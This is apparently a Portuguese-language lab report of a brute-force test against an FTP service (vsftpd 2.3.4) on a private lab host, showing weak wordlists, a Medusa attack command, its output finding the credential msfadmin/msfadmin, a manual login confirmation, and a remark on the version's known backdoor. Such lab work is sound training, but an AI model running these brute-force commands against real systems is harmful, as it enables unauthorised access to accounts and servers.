# Teste 1 — Força Bruta em FTP

**Alvo**: `172.18.71.128:21` (vsftpd 2.3.4)
**Ferramenta**: Medusa

## Wordlists

Criadas de forma simples via `echo`, com usuários/senhas comuns e previsíveis — propositalmente fracas, para simular más práticas de configuração:

```bash
echo -e 'user\nmsfadmin\nadmin\nroot' > users.txt
echo -e '123456\npassword\nqwerty\nmsfadmin' > pass.txt
```

- `users.txt`: 4 usuários (user, msfadmin, admin, root)
- `pass.txt`: 4 senhas (123456, password, qwerty, msfadmin)
- Total: 16 combinações possíveis

## Comando de ataque

```bash
medusa -h 172.18.71.128 -U users.txt -P pass.txt -M ftp -t 6
```

- `-h`: host alvo
- `-U` / `-P`: wordlists de usuários e senhas
- `-M ftp`: módulo FTP
- `-t 6`: 6 threads paralelas

## Resultado

```
ACCOUNT CHECK: [ftp] Host: 172.18.71.128 ... User: user (1 of 4, 1 complete) Password: password ...
ACCOUNT CHECK: [ftp] Host: 172.18.71.128 ... User: user (1 of 4, 1 complete) Password: 123456 ...
ACCOUNT CHECK: [ftp] Host: 172.18.71.128 ... User: user (1 of 4, 1 complete) Password: qwerty ...
ACCOUNT CHECK: [ftp] Host: 172.18.71.128 ... User: user (1 of 4, 1 complete) Password: msfadmin ...
ACCOUNT CHECK: [ftp] Host: 172.18.71.128 ... User: msfadmin (2 of 4, 1 complete) Password: 123456 ...
ACCOUNT CHECK: [ftp] Host: 172.18.71.128 ... User: msfadmin (2 of 4, 1 complete) Password: password ...
ACCOUNT CHECK: [ftp] Host: 172.18.71.128 ... User: msfadmin (2 of 4, 2 complete) Password: msfadmin ...
ACCOUNT FOUND: [ftp] Host: 172.18.71.128 User: msfadmin Password: msfadmin [SUCCESS]
```

✅ **Credencial válida encontrada**: `msfadmin` / `msfadmin`

A credencial foi encontrada na 7ª tentativa (de até 16 possíveis), com o usuário `msfadmin` combinado com a senha de mesmo nome — um padrão clássico de credencial padrão/fraca.

## Validação manual do acesso

Para confirmar que a credencial encontrada pelo Medusa realmente concede acesso (e não é um falso positivo), o login foi validado manualmente via cliente FTP:

```
$ ftp 172.18.71.128
Connected to 172.18.71.128.
220 (vsFTPd 2.3.4)
Name (172.18.71.128:kali): msfadmin
331 Please specify the password.
Password:
230 Login successful.
Remote system type is UNIX.
Using binary mode to transfer files.
```

✅ Acesso confirmado: **230 Login successful**.

## Observação adicional

A versão `vsftpd 2.3.4` identificada no reconhecimento (Nmap) é publicamente conhecida por conter um backdoor (CVE-2011-2523) introduzido maliciosamente em um dos pacotes de distribuição — ou seja, além da fragilidade de credenciais exercitada aqui, essa versão específica também seria vulnerável a um vetor de exploração direta (fora do escopo deste teste de força bruta).
